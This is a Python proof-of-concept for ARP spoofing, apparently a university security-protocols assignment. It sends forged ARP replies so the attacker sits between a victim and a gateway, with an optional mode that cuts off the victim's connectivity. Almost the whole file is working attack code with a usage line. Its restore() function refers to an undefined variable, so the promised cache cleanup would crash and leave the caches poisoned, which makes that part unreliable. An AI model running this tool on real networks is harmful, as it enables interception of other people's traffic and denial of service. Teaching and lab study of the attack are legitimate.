#!/usr/bin/env python3
"""
arp_spoof.py - Educational ARP cache poisoning (MITM) Proof-of-Concept.

Security Protocols assignment - Topic: ARP Spoofing
Team 5: Yahia El Mehdi Mehzoum, Mohamed El Harchali

===========================================================================
 ETHICAL / LEGAL NOTICE
===========================================================================
This script is provided STRICTLY for educational purposes and MUST only be
run inside an isolated lab (host-only virtual machines) that you own and
control. Running it against machines, networks or people without explicit
written authorization is illegal in most jurisdictions. The authors and
the course staff accept no responsibility for misuse.
===========================================================================

What it does
------------
Places the attacker machine between a *victim* and the *gateway* by sending
forged ARP replies to both:

    - It tells the VICTIM : "the gateway IP is at <attacker MAC>"
    - It tells the GATEWAY: "the victim IP  is at <attacker MAC>"

Both hosts then send their traffic for each other to the attacker. With IP
forwarding enabled on the attacker, packets are transparently relayed, so
the victim keeps working while the attacker can observe (e.g. in Wireshark)
all traffic in both directions - a classic man-in-the-middle position.

On exit (Ctrl-C) it RESTORES the two caches by broadcasting the correct
MAC<->IP mappings, so the lab is left in a clean state.

Usage
-----
    sudo python3 arp_spoof.py -t 10.0.0.5 -g 10.0.0.1 -i eth0

Requirements
------------
    - Python 3.8+
    - scapy  (pip install -r requirements.txt)
    - Linux attacker VM with IP forwarding enabled:
          sudo sysctl -w net.ipv4.ip_forward=1
"""

import argparse
import os
import sys
import time

try:
    from scapy.all import ARP, Ether, srp, sendp, get_if_hwaddr, conf
except ImportError:
    sys.exit("[!] scapy is not installed. Run: pip install -r requirements.txt")


def enable_ip_forwarding() -> None:
    """Turn on IPv4 forwarding so the victim keeps connectivity (silent MITM)."""
    path = "/proc/sys/net/ipv4/ip_forward"
    try:
        with open(path, "r") as fh:
            if fh.read().strip() == "1":
                print("[*] IP forwarding already enabled.")
                return
        with open(path, "w") as fh:
            fh.write("1\n")
        print("[*] IP forwarding enabled.")
    except PermissionError:
        print("[!] Could not write ip_forward (run as root). "
              "Enable it manually: sudo sysctl -w net.ipv4.ip_forward=1")


def disable_ip_forwarding() -> None:
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as fh:
            fh.write("0\n")
        print("[*] IP forwarding disabled.")
    except Exception:
        pass


def get_mac(ip: str, iface: str, timeout: int = 3) -> str:
    """Resolve the real MAC of <ip> by sending a legitimate ARP who-has request."""
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    answered, _ = srp(packet, iface=iface, timeout=timeout, verbose=False, retry=2)
    for _, reply in answered:
        return reply.hwsrc
    raise RuntimeError(f"Could not resolve MAC for {ip}. Is the host up and on {iface}?")


def spoof(target_ip: str, target_mac: str, spoof_ip: str, attacker_mac: str,
          iface: str) -> None:
    """
    Send ONE forged ARP reply telling <target_ip> that <spoof_ip> lives at the
    attacker's MAC. op=2 is an ARP reply (is-at).
    """
    packet = Ether(dst=target_mac) / ARP(
        op=2,                 # 2 = is-at (reply)
        pdst=target_ip,       # who we lie to
        hwdst=target_mac,     # that host's real MAC
        psrc=spoof_ip,        # the IP we impersonate (e.g. the gateway)
        hwsrc=attacker_mac,   # our MAC -> cache gets poisoned to point at us
    )
    sendp(packet, iface=iface, verbose=False)


def restore(dst_ip: str, dst_mac: str, src_ip: str, src_mac: str,
            iface: str, count: int = 5) -> None:
    """
    Undo the poisoning by broadcasting the CORRECT mapping several times so
    both caches relearn the truth before we quit.
    """
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=dst_ip, hwdst=dst_mac, psrc=src_ip, hwsrc=src_mac)
    sendp(packet, iface=iface, count=count, verbose=False)


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Educational ARP spoofing / MITM PoC (isolated lab only).")
    parser.add_argument("-t", "--target", required=True,
                        help="Victim IP address (e.g. 10.0.0.5)")
    parser.add_argument("-g", "--gateway", required=True,
                        help="Gateway/second-host IP address (e.g. 10.0.0.1)")
    parser.add_argument("-i", "--iface", default=conf.iface,
                        help="Network interface to use (default: scapy default)")
    parser.add_argument("--interval", type=float, default=2.0,
                        help="Seconds between poisoning rounds (default: 2.0)")
    parser.add_argument("--no-forward", action="store_true",
                        help="Do NOT enable IP forwarding (half-duplex / DoS mode)")
    args = parser.parse_args()

    if os.geteuid() != 0:
        sys.exit("[!] This script needs root privileges (raw sockets). Use sudo.")

    iface = args.iface
    attacker_mac = get_if_hwaddr(iface)
    print(f"[*] Interface      : {iface}")
    print(f"[*] Attacker MAC   : {attacker_mac}")

    print("[*] Resolving real MAC addresses of the two hosts...")
    try:
        target_mac = get_mac(args.target, iface)
        gateway_mac = get_mac(args.gateway, iface)
    except RuntimeError as err:
        sys.exit(f"[!] {err}")

    print(f"[*] Victim  {args.target:<15} -> {target_mac}")
    print(f"[*] Gateway {args.gateway:<15} -> {gateway_mac}")

    if not args.no_forward:
        enable_ip_forwarding()
    else:
        print("[*] IP forwarding left OFF: victim will lose connectivity (DoS).")

    print("[*] Poisoning started. Press Ctrl-C to stop and restore.\n")
    sent = 0
    try:
        while True:
            # Lie to the victim: "gateway is at attacker MAC"
            spoof(args.target, target_mac, args.gateway, attacker_mac, iface)
            # Lie to the gateway: "victim is at attacker MAC"
            spoof(args.gateway, gateway_mac, args.target, attacker_mac, iface)
            sent += 2
            print(f"\r[+] Forged ARP replies sent: {sent}", end="", flush=True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] Ctrl-C caught. Restoring ARP caches...")
        restore(args.target, target_mac, args.gateway, gateway_mac, iface)
        restore(args.gateway, gateway_mac, args.target, target_mac, iface)
        if not args.no_forward:
            disable_ip_forwarding()
        print("[*] Caches restored. Lab is clean. Bye.")


if __name__ == "__main__":
    main()
